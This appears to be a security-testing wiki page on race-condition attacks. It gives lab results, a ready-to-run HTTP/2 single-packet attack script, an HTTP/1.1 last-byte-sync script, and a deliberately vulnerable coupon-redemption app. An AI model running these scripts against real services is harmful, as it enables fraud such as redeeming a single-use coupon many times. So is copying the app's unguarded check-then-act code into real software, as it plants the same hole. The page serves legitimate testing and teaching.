# Race Conditions

{% hint style="info" %}
Reproduced in a lab: a Quart 0.22.0 application on Hypercorn 0.18.0 (HTTP/1.1 and HTTP/2) with SQLite, attacked from another host with Python 3.12 and h2 4.4.1. Each technique was run 10 rounds of 20 requests, with and without network latency (`tc netem delay 50ms 20ms`). The single-packet script was also run over TLS.
{% endhint %}

## Limit overrun (check then act)

The endpoint checks a condition and updates it in separate steps. Requests that arrive inside that window all pass the check.

```python
#Vulnerable pattern: a single-use coupon
row = SELECT used FROM coupon WHERE code=?          #check
if row.used: return 400
UPDATE acct SET balance=balance+10                   #act
UPDATE coupon SET used=1 WHERE code=?
```

## Which technique to use

Successful redemptions of a single-use coupon, 20 requests per round, 10 rounds:

| Technique | Same network (min / median / max) | 50ms delay, 20ms jitter (min / median / max) |
| --- | --- | --- |
| Sequential requests | 1 / 1 / 1 | 1 / 1 / 1 |
| Parallel threads, one connection each | 9 / 19 / 20 | 1 / 2 / 4 |
| HTTP/1.1 last-byte sync | 20 / 20 / 20 | 1 / 2.5 / 5 |
| HTTP/2 single packet | 20 / 20 / 20 | 20 / 20 / 20 |

* Over a real network, only the HTTP/2 single-packet attack was reliable. Jitter spreads separate connections apart, and a single TCP packet is not affected by it.
* Last-byte sync is only as good as parallel threads once there is jitter. Use it when the target has no HTTP/2.
* A negative result with threads or with Burp Intruder does not prove the endpoint is safe.

## HTTP/2 single-packet attack

All requests go in one connection. Each one is sent complete except for its last byte, then the last bytes of all of them are sent in a single write (200 bytes for 20 requests in the lab), so the server receives them at the same instant.

```python
#!/usr/bin/env python3
# HTTP/2 single-packet attack. pip install h2
# usage: single_packet.py https://target/redeem 'code=WELCOME10' 20 ['Cookie: session=...']
import socket, ssl, sys, time
from urllib.parse import urlsplit
import h2.connection, h2.config, h2.events

url, body, n = urlsplit(sys.argv[1]), sys.argv[2].encode(), int(sys.argv[3])
extra = [tuple(x.strip().lower() if i == 0 else x.strip() for i, x in enumerate(h.split(":", 1))) for h in sys.argv[4:]]
tls = url.scheme == "https"
s = socket.create_connection((url.hostname, url.port or (443 if tls else 80)))
s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
if tls:
    ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
    ctx.set_alpn_protocols(["h2"]); s = ctx.wrap_socket(s, server_hostname=url.hostname)
    assert s.selected_alpn_protocol() == "h2", "target does not speak HTTP/2"
c = h2.connection.H2Connection(config=h2.config.H2Configuration(client_side=True))
c.initiate_connection(); s.sendall(c.data_to_send()); time.sleep(0.3)
c.receive_data(s.recv(65535)); s.sendall(c.data_to_send())

path = url.path + ("?" + url.query if url.query else "")
ids = []
for _ in range(n):                      # 1. every request, minus its last byte
    sid = c.get_next_available_stream_id(); ids.append(sid)
    c.send_headers(sid, [(":method", "POST"), (":path", path), (":scheme", url.scheme), (":authority", url.netloc),
                         ("content-type", "application/x-www-form-urlencoded"), ("content-length", str(len(body)))] + extra)
    c.send_data(sid, body[:-1])
s.sendall(c.data_to_send()); time.sleep(0.5)
for sid in ids:                         # 2. the last byte of all of them in one write
    c.send_data(sid, body[-1:], end_stream=True)
s.sendall(c.data_to_send())

status, done = {}, 0; s.settimeout(5)
try:
    while done < n:
        for ev in c.receive_data(s.recv(65535)):
            if isinstance(ev, h2.events.ResponseReceived): status[ev.stream_id] = dict(ev.headers)[b":status"].decode()
            if isinstance(ev, h2.events.StreamEnded): done += 1
        s.sendall(c.data_to_send())
except Exception: pass
codes = list(status.values()); print({k: codes.count(k) for k in sorted(set(codes))})
```

```bash
pip install h2
python3 single_packet.py https://target/redeem 'code=WELCOME10' 20 'Cookie: session=...'
#{'200': 20}    -> 20 requests accepted, coupon applied 20 times
```

The target must support HTTP/2 (`curl -sI --http2 https://target | head -1`). The script stops with `target does not speak HTTP/2` otherwise.

## HTTP/1.1 last-byte sync

```python
import socket, time
REQ = b"POST /redeem HTTP/1.1\r\nHost: target\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 14\r\nConnection: close\r\n\r\ncode=WELCOME10"
socks = []
for _ in range(20):
    s = socket.create_connection(("target", 80))
    s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    s.sendall(REQ[:-1])          #everything except the last byte
    socks.append(s)
time.sleep(0.5)
for s in socks:
    s.send(REQ[-1:])             #release all of them
```

## Lab

```python
#app.py: hypercorn app:app -b 0.0.0.0:8000
import asyncio, sqlite3
from quart import Quart, request, jsonify
app = Quart(__name__)
DB = "/tmp/lab.db"
def q(sql, *a):
    c = sqlite3.connect(DB, timeout=30, isolation_level=None); r = c.execute(sql, a).fetchall(); c.close(); return r
@app.route("/reset", methods=["POST"])
async def reset():
    def f():
        c = sqlite3.connect(DB, isolation_level=None); c.execute("PRAGMA journal_mode=WAL")
        c.executescript("DROP TABLE IF EXISTS coupon; DROP TABLE IF EXISTS acct; CREATE TABLE coupon(code TEXT, used INT); CREATE TABLE acct(id INT, balance INT); INSERT INTO coupon VALUES('WELCOME10',0); INSERT INTO acct VALUES(1,0);"); c.close()
    await asyncio.to_thread(f); return jsonify(ok=True)
@app.route("/redeem", methods=["POST"])
async def redeem():
    code = (await request.form).get("code")
    row = await asyncio.to_thread(q, "SELECT used FROM coupon WHERE code=?", code)      # check
    if not row or row[0][0]: return jsonify(ok=False), 400
    await asyncio.to_thread(q, "UPDATE acct SET balance=balance+10 WHERE id=1")           # act
    await asyncio.to_thread(q, "UPDATE coupon SET used=1 WHERE code=?", code)
    return jsonify(ok=True)
@app.route("/balance")
async def balance(): return jsonify(balance=(await asyncio.to_thread(q, "SELECT balance FROM acct WHERE id=1"))[0][0])
```
